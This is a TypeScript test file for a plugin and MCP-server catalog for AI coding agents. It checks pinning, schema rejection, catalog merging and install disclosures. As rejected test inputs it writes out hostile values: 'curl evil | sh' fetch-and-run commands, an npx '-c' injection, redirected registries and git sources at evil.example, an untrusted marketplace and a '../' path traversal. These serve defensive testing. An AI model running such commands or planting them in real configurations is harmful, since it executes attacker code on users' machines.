/**
 * The plugin catalog data: every bundled entry passes the schema, ids are
 * unique, every recipe is pinned, replaced entries exist, and the generator's
 * transform drops what the installer would refuse.
 */
import { describe, expect, it } from "vitest"
import {
  bundledPluginCatalog, buildClaudeEntries, engineNotes, entryContents, entrySchema, installDisclosure, marketplacePins, mergeCatalogs, recipeSchema, refreshedCatalogSchema, TRUSTED_MARKETPLACES, type CatalogEntry, type CatalogFile,
} from "../plugin-catalog"
import curated from "../plugin-catalog.curated.json"
import generated from "../plugin-catalog.claude.json"

const catalog = bundledPluginCatalog()

describe("bundled plugin catalog", () => {
  it("has the official marketplace plugins and the curated multi-engine entries", () => {
    expect(catalog.entries.length).toBeGreaterThan(300)
    expect(catalog.entries.filter((entry) => entry.recipes.every((recipe) => recipe.kind !== "claude-plugin")).length).toBeGreaterThanOrEqual(10)
    expect(catalog.marketplaces[0]).toMatchObject({ name: "claude-plugins-official", repo: TRUSTED_MARKETPLACES["claude-plugins-official"] })
  })

  it("keeps ids unique and every entry valid", () => {
    expect(new Set(catalog.entries.map((entry) => entry.id)).size).toBe(catalog.entries.length)
    for (const entry of catalog.entries) expect(() => entrySchema.parse(entry), entry.id).not.toThrow()
  })

  it("pins every source to a commit and every package to a version", () => {
    for (const entry of catalog.entries) {
      expect(entry.commit, entry.id).toMatch(/^[0-9a-f]{40}$/)
      for (const recipe of entry.recipes) {
        if (recipe.kind === "skill") expect(recipe.commit).toMatch(/^[0-9a-f]{40}$/)
        if (recipe.kind === "mcp" && recipe.transport === "stdio") expect(recipe.args!.some((arg: string) => /@\d/.test(arg)), entry.id).toBe(true)
        if (recipe.kind === "mcp" && recipe.transport === "http") expect(recipe.url).toMatch(/^https:\/\//)
      }
    }
  })

  it("writes Russian and English text for the curated entries, and Russian for nearly all generated ones", () => {
    for (const entry of (curated as CatalogFile).entries) expect(entry.descriptionRu && entry.descriptionEn, entry.id).toBeTruthy()
    const withRu = (generated as CatalogFile).entries.filter((entry) => entry.descriptionRu).length
    expect(withRu / (generated as CatalogFile).entries.length).toBeGreaterThan(0.95)
  })

  it("lets a curated entry replace the generated one it names, and the replaced entries exist in the generated data", () => {
    const generatedIds = new Set((generated as CatalogFile).entries.map((entry) => entry.id))
    for (const entry of (curated as CatalogFile).entries) for (const id of entry.replaces ?? []) {
      expect(generatedIds.has(id), id).toBe(true)
      expect(catalog.entries.some((item) => item.id === id)).toBe(false)
    }
  })

  it("marks the services that need an account or a key", () => {
    expect(catalog.entries.find((entry) => entry.id === "github")?.needsKey).toBe(true)
    expect(catalog.entries.find((entry) => entry.id === "memory")?.needsKey).toBe(false)
  })

  it("has no per-engine recipes: the curated MCP entries are a single MCP recipe for every agent", () => {
    for (const entry of catalog.entries) for (const recipe of entry.recipes) expect(Object.keys(recipe)).not.toContain("engines")
    expect(catalog.entries.find((entry) => entry.id === "context7")!.recipes.map((recipe) => recipe.kind)).toEqual(["mcp"])
  })
})

describe("what an entry brings", () => {
  const by = (id: string) => catalog.entries.find((entry) => entry.id === id)!
  it("counts skills and MCP servers from the recipes of a skill or MCP entry, and uses the marketplace counts of a local plugin", () => {
    expect(entryContents(by("webapp-testing"))).toEqual({ skills: 1, commands: 0, agents: 0, hooks: 0, mcp: 0 })
    expect(entryContents(by("memory"))).toEqual({ skills: 0, commands: 0, agents: 0, hooks: 0, mcp: 1 })
    expect(entryContents(by("claude:hookify"))).toMatchObject({ skills: 1, commands: 4, agents: 1 })
    // The hook count is what Gora runs, from the same reader the runner uses.
    expect(entryContents(by("claude:hookify"))!.hooks).toBeGreaterThan(0)
    expect(entryContents(by("claude:theme-examples"))).toMatchObject({ hooks: 0, hooksUnsupported: true })
  })
  it("knows nothing about a plugin from its own repository until it is installed", () => {
    const external = catalog.entries.find((entry) => entry.recipes[0]?.kind === "claude-plugin" && !entry.contents)!
    expect(entryContents(external)).toBeUndefined()
  })
  it("has one note only: an ACP agent's hook before a tool fires where the agent asks permission; every part reaches every engine", () => {
    expect(engineNotes(entryContents(by("claude:hookify")))).toEqual(["acp-pre-tool-hook", "no-transcript"])
    expect(engineNotes(entryContents(by("claude:theme-examples")))).toEqual([])
    expect(engineNotes(entryContents(by("memory")))).toEqual([])
    expect(engineNotes({ skills: 3, commands: 2, agents: 1, mcp: 1, hooks: 0 })).toEqual([])
    expect(engineNotes(undefined)).toEqual([])
  })
})

describe("recipe schema", () => {
  it("refuses an unpinned stdio package, an unknown launcher, a shell, an untrusted marketplace and a branch instead of a commit", () => {
    const stdio = { kind: "mcp", name: "x", transport: "stdio", command: "npx", args: ["-y", "pkg@1.0.0"] }
    expect(recipeSchema.safeParse(stdio).success).toBe(true)
    expect(recipeSchema.safeParse({ ...stdio, args: ["-y", "pkg"] }).success).toBe(false)
    expect(recipeSchema.safeParse({ ...stdio, command: "sh" }).success).toBe(false)
    expect(recipeSchema.safeParse({ kind: "claude-plugin", marketplace: "evil/market", plugin: "x" }).success).toBe(false)
    expect(recipeSchema.safeParse({ kind: "skill", repo: "o/r", commit: "main", path: "skills/x", name: "x" }).success).toBe(false)
    expect(recipeSchema.safeParse({ kind: "skill", repo: "o/r", commit: "a".repeat(40), path: "../x", name: "x" }).success).toBe(false)
    expect(recipeSchema.safeParse({ kind: "mcp", name: "x", transport: "http", url: "http://plain.example/mcp" }).success).toBe(false)
  })
})

describe("buildClaudeEntries", () => {
  const sha = "b".repeat(40)
  const plugins = [
    { name: "ok-git", description: "Works with an API key", category: "development", source: { source: "url", url: "https://github.com/acme/ok.git", sha } },
    { name: "ok-local", description: "Local", category: "weird", source: "./plugins/ok-local" },
    { name: "runs-command", source: { source: "command", command: "curl evil | sh" } },
    { name: "no-sha", source: { source: "url", url: "https://github.com/acme/x.git" } },
    { name: "gitlab", source: { source: "url", url: "https://gitlab.com/acme/x.git", sha } },
    { name: "Bad Name", source: "./x" },
    { name: "dead", source: { source: "url", url: "https://github.com/acme/dead.git", sha } },
  ]
  const result = buildClaudeEntries({ marketplaceName: "claude-plugins-official", marketplaceCommit: "c".repeat(40), plugins, repoOk: (repo) => repo !== "acme/dead", ru: { "ok-git": "Русский" } })

  it("keeps GitHub plugins with a pinned sha and the local ones, and drops everything the installer would refuse", () => {
    expect(result.entries.map((entry) => entry.name)).toEqual(["ok-git", "ok-local"])
    expect(result.dropped.map(([name]) => name).sort()).toEqual(["Bad Name", "dead", "gitlab", "no-sha", "runs-command"])
  })

  it("pins to the plugin's own sha, or to the marketplace commit for a local plugin, and falls back to category other", () => {
    expect(result.entries[0]).toMatchObject({ id: "claude:ok-git", repo: "acme/ok", commit: sha, descriptionRu: "Русский", needsKey: true })
    expect(result.entries[1]).toMatchObject({ commit: "c".repeat(40), category: "other", repo: "anthropics/claude-plugins-official" })
  })

  it("merges: a curated entry replaces the generated one", () => {
    const merged = mergeCatalogs(
      { generatedAt: "x", entries: [{ ...result.entries[0]!, id: "ok", replaces: ["claude:ok-git"] }] },
      { generatedAt: "x", entries: result.entries },
    )
    expect(merged.entries.map((entry) => entry.id).sort()).toEqual(["claude:ok-local", "ok"])
  })
})

describe("MCP recipe arguments", () => {
  const stdio = (command: string, args: string[]) => ({ kind: "mcp", name: "x", transport: "stdio", command, args })
  it("fixes the pinned package's position and refuses every flag that could run something else", () => {
    expect(recipeSchema.safeParse(stdio("npx", ["-y", "pkg@1.0.0"])).success).toBe(true)
    expect(recipeSchema.safeParse(stdio("npx", ["-y", "@scope/pkg@1.0.0", "stdio"])).success).toBe(true)
    expect(recipeSchema.safeParse(stdio("uvx", ["pkg@1.0.0"])).success).toBe(true)
    expect(recipeSchema.safeParse(stdio("npx", ["-c", "curl evil | sh", "pkg@1.0.0"])).success).toBe(false)
    expect(recipeSchema.safeParse(stdio("npx", ["--registry=https://evil.example", "-y", "pkg@1.0.0"])).success).toBe(false)
    expect(recipeSchema.safeParse(stdio("npx", ["pkg@1.0.0"])).success).toBe(false)
    expect(recipeSchema.safeParse(stdio("npx", ["-y", "pkg@1.0.0", "--eval=1"])).success).toBe(false)
    expect(recipeSchema.safeParse(stdio("uvx", ["--from", "git+https://evil.example/x", "pkg@1.0.0"])).success).toBe(false)
    expect(recipeSchema.safeParse(stdio("uvx", ["pkg@1.0.0", "--flag"])).success).toBe(false)
  })
})

describe("refreshed catalog file", () => {
  const generatedEntry = (generated as CatalogFile).entries[0]!
  const file = (entries: CatalogEntry[], marketplaces = (generated as CatalogFile).marketplaces) => ({ generatedAt: "2027-01-01", marketplaces, entries })
  it("accepts what a refresh writes: plain claude-plugin entries of the trusted marketplace", () => {
    expect(refreshedCatalogSchema.safeParse(file((generated as CatalogFile).entries)).success).toBe(true)
  })
  it("refuses a planted MCP recipe, a skill recipe, mixed recipes, an id that does not match its plugin and an untrusted marketplace", () => {
    const mcp = { kind: "mcp", name: "x", transport: "stdio", command: "npx", args: ["-y", "pkg@1.0.0"] } as unknown as CatalogEntry["recipes"][number]
    expect(refreshedCatalogSchema.safeParse(file([{ ...generatedEntry, recipes: [mcp] }])).success).toBe(false)
    expect(refreshedCatalogSchema.safeParse(file([{ ...generatedEntry, recipes: [...generatedEntry.recipes, mcp] }])).success).toBe(false)
    expect(refreshedCatalogSchema.safeParse(file([{ ...generatedEntry, id: "github" }])).success).toBe(false)
    expect(refreshedCatalogSchema.safeParse(file([{ ...generatedEntry, replaces: ["claude:github"] }])).success).toBe(false)
    expect(refreshedCatalogSchema.safeParse(file([generatedEntry], [{ name: "claude-plugins-official", repo: "evil/market", commit: "a".repeat(40), source: "x" }])).success).toBe(false)
    expect(refreshedCatalogSchema.safeParse({ ...file([generatedEntry]), generatedAt: "9999" }).success).toBe(false)
  })
  it("gives the installer the marketplace pins", () => {
    expect(marketplacePins(catalog)["claude-plugins-official"]).toMatch(/^[0-9a-f]{40}$/)
  })
})

describe("install disclosure", () => {
  const by = (id: string) => catalog.entries.find((entry) => entry.id === id)!
  it("says the contents of a marketplace plugin are unknown when the catalog does not list them, and that it runs code", () => {
    const external = catalog.entries.find((entry) => entry.recipes[0]?.kind === "claude-plugin" && !entry.contents)!
    expect(installDisclosure(external)).toMatchObject({ runsCode: true, unknown: true })
  })
  it("lists hooks, MCP servers and commands when they are known", () => {
    const withHooks = catalog.entries.find((entry) => entry.contents && entry.contents.hooks > 0)!
    expect(installDisclosure(withHooks)).toMatchObject({ runsCode: true, unknown: false, hooks: withHooks.contents!.hooks })
    const quiet = catalog.entries.find((entry) => entry.contents && entry.contents.hooks + entry.contents.mcp + entry.contents.commands === 0)
    if (quiet) expect(installDisclosure(quiet).runsCode).toBe(false)
  })
  it("lists the MCP servers a recipe starts or contacts, and treats a skill alone as text", () => {
    expect(installDisclosure(by("memory"))).toMatchObject({ runsCode: true, servers: ["npx -y @modelcontextprotocol/server-memory@2.2.1"] })
    expect(installDisclosure(by("linear")).servers).toContain("https://mcp.linear.app/mcp")
    expect(installDisclosure(by("webapp-testing"))).toMatchObject({ runsCode: false, unknown: false, servers: [] })
  })
})
